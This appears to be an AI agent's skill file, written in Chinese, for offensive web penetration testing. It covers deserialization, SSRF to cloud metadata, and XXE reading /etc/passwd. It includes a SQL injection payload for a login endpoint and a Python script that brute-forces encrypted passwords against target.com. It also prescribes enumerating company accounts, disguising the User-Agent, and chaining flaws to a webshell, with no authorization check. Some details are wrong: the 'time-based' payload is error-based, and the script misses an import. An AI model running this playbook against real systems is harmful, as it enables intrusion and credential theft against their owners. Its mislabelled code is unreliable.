---
name: red-team-web
description: |
  当需要进行Web渗透测试、发现Web漏洞、SQL注入、文件上传、反序列化、SSRF、XXE、逻辑漏洞、弱口令、爆破、API安全测试、越权测试等任务时使用此技能。 触发词包括：Web渗透、Web漏洞、SQL注入、文件上传、反序列化、SSRF、XXE、逻辑漏洞、弱口令、爆破、API安全、越权测试、IDOR、参数逻辑跳过。
agent_created: true
---

# red-team-web · Web 渗透测试 Skill

> Web 渗透专项 Skill。覆盖 Web 通用漏洞利用、SQL 注入、API 安全测试、弱口令爆破。

---

## 一、触发场景

本 Skill 在以下场景自动触发：

1. 用户要求对 Web 应用进行渗透测试
2. 用户提到 SQL 注入、文件上传、反序列化、SSRF、XXE 等 Web 漏洞
3. 用户要求进行 API 安全测试或越权测试
4. 用户发现登录口，要求进行弱口令测试
5. 用户提到"打点"、"WebShell"、"Getshell"等关键词

---

## 二、标准工作流（Phase 2 测试阶段）

按以下顺序执行，根据目标技术栈调整：

### Step 1：漏洞扫描与利用（Web 通用漏洞）

```
目标：发现并利用 Web 通用漏洞

执行动作：
  - SQL 注入测试（见 Step 2）
  - 文件上传漏洞：
      (1) 前端校验绕过（禁用 JS / 抓包改后缀）
      (2) 服务端校验绕过（MIME 绕过 / 00 截断 / 解析漏洞）
      (3) 解析漏洞利用（IIS 6.0 / Nginx / Apache）
  - 反序列化漏洞：
      (1) Shiro（Cookie  remember-me 字段）
      (2) Fastjson（JSON 请求体）
      (3) WebLogic（XML 请求体）
  - SSRF：
      (1) 云元数据窃取（http://169.254.169.254/）
      (2) Redis 利用（Gopher 协议）
  - XXE：
      (1) Blind XXE（带外通道）
      (2) 文件读取（file:///etc/passwd）

输出归档：work-space/[目标]/findings/vuln-list.json
```

### Step 2：SQL 注入专项测试

```
目标：发现并利用 SQL 注入漏洞

执行动作：
  - 判断数据库类型（MySQL / MSSQL / Oracle / PostgreSQL / 达梦 DB）
  - 测试注入点（参数 / Cookie / Header）
  - 选择注入类型：
      (1) 联合查询注入（Union）
      (2) 报错注入
      (3) 布尔盲注
      (4) 时间盲注

特殊情况：
  - 加密上下文注入：
      (1) 明文参数（如 username）→ 直接注入
      (2) 加密参数（如 password）→ 先逆向前端加密算法，再注入
      (3) 实战案例：/checkLogin 接口 SQL 时间盲注（username 参数）

输出归档：work-space/[目标]/vulns/SQL注入_*.md
```

### Step 3：API 安全测试（越权与逻辑漏洞）

```
目标：发现 API 接口越权、参数逻辑跳过等漏洞

执行动作：
  - 水平越权（IDOR）：
      (1) 抓取正常请求
      (2) 修改用户 ID（如 /api/v4/users/{id}）
      (3) 观察响应是否返回其他用户数据
  - 垂直越权：
      (1) 低权限 Token 访问高权限接口
      (2) 观察是否成功执行
  - 参数逻辑跳过：
      (1) 多步骤业务流（type=step1 → step2 → step3）
      (2) 功能编号型（GetPwd1 → GetPwd2 → GetPwd3）
      (3) 状态机模型（status=input → verify → complete）
      (4) 尝试跳过中间步骤（如直接访问 step3）
  - 验证码绕过：
      (1) 服务端未强绑定 Session/Token
      (2) 验证码重复使用
      (3) 验证码爆破

输出归档：work-space/[目标]/vulns/越权漏洞_*.md
```

### Step 4：弱口令与爆破（若有登录口）

```
目标：发现弱口令、默认口令

执行前检查：
  ✅ 是否已测试"是否存在弱口令（Top10）"？
  ✅ 是否已测试"是否受验证码保护"？
  ✅ 是否已测试"账号锁定策略（触发阈值）"？
  ❌ 禁止无脑暴力破解！

执行动作：
  - 默认口令检测（查找操作手册 / GitHub 仓库搜索）
  - 密码构造技巧（通过企查查收集公司信息，构造密码字典）
  - 加密上下文批量弱口令：
      (1) 先逆向密码加密算法（DES-ECB-PKCS7 / 其他）
      (2) 本地 Python 脚本批量加密 Top100 密码
      (3) curl.exe 发起并发请求（限频：10 次后休眠 60 秒）
  - 用户枚举（User Enumeration）：
      (1) 观察"存在但密码错误"与"不存在用户"的不同响应
      (2) 全量枚举企业账号

输出归档：work-space/[目标]/findings/credentials.txt
```

---

## 三、核心技巧速查

### 前端加密上下文注入技巧

```python
# 实战案例：/checkLogin 接口
#   username 参数明文传输 → 直接在 username 中注入 Payload
#   password 参数加密传输 → 先逆向加密算法，再注入

# 时间盲注 Payload（username 参数）
username: "admin' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT database()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- "
password: "任意值（或加密后的值）"

# 若 password 也需注入：
#   1. 逆向加密算法（DES-ECB-PKCS7）
#   2. 在明文密码中注入 Payload
#   3. 加密后再发送
```

### 加密上下文批量弱口令脚本框架

```python
import time, subprocess, base64
from pyDes import des, PAD_PKCS5

def encrypt_password(username, password):
    # DES-ECB-PKCS7 加密
    key = username.ljust(8)[:8]  # 用户名空格补齐至8字节，取前8字节
    cipher = des(key, ECB, pad=None, padmode=PAD_PKCS5)
    encrypted = cipher.encrypt(password)
    return base64.b64encode(encrypted).decode()

TOP100_PASSWORDS = ["123456", "admin", "111111", ...]

COUNT = 0
for pwd in TOP100_PASSWORDS:
    enc_pwd = encrypt_password("admin", pwd)
    # 使用 curl.exe 发送请求
    cmd = [
        "curl.exe",
        "-X", "POST",
        "-H", "Content-Type: multipart/form-data",
        "-d", f"username=admin&password={enc_pwd}",
        "http://target.com/checkLogin"
    ]
    result = subprocess.run(cmd, capture_output=True, text=True)
    COUNT += 1
    if COUNT % 10 == 0:
        print(f"[*] 已测试{COUNT}次，休眠60秒...")
        time.sleep(60)
```

---

## 四、红队红线（强制执行）

```
[铁律4] 漏洞发散思维
  └── 严禁孤立看待低危漏洞
      必须实现全漏洞链条的动态组合：
        SQL注入 → 读取密码 → 登录后台 → getshell
        越权 → 获取管理员账号 → 重置密码 → 登录

[铁律5] 接口安全底线
  └── 登录验证接口严格禁止执行无脑的账号密码暴力破解
      必须先测试：
        (1) 是否存在弱口令（Top10）
        (2) 是否受验证码保护
        (3) 账号锁定策略（触发阈值）

[铁律6] 调用守则
  └── 禁止越过标准化 Skill 直接使用原始 curl 发起攻击
      必须使用：
        curl.exe（打包版本，带 User-Agent 伪装）
        或调用集成了 MCP 协议的 Skill 模块
```

---

## 五、与其他 Skill 的协同

```
red-team-recon
  ↓ 输出：技术栈信息、API 端点
red-team-frontend-reverse
  ↓ 输出：加密算法、密钥
red-team-web（本 Skill）
  ↓ 输出：Web 漏洞列表、初始立足点（WebShell / 凭据）
red-team-internal
  ↓ 输出：域控权限、横向移动路径
red-team-workflow
  ↓ 输出：完整报告
```

---

## 六、参考资料

本 Skill 的详细技术细节存储在 `references/` 目录：

| 文件 | 内容 |
|------|------|
| `references/01_Web漏洞利用.md` | SQL注入/文件上传/反序列化/SSRF/XXE/逻辑漏洞 |
| `references/02_弱口令与爆破.md` | Burp/Hydra/默认口令/Kerberoasting |
| `references/03_钓鱼与社会工程学.md` | 钓鱼邮件/Gophish/近源攻击 |
| `references/01_SQL注入专项细则.md` | 全库种注入/加密上下文注入技巧 |
| `references/01_API安全测试细则.md` | IDOR越权/参数逻辑跳过/凭据链组合 |
| `references/01_工具速查表.md` | 信息收集/漏洞利用/内网/免杀/C2工具速查 |

---

**版本**：v1.0
**最后更新**：2026-06-15
**状态**：✅ 已完成
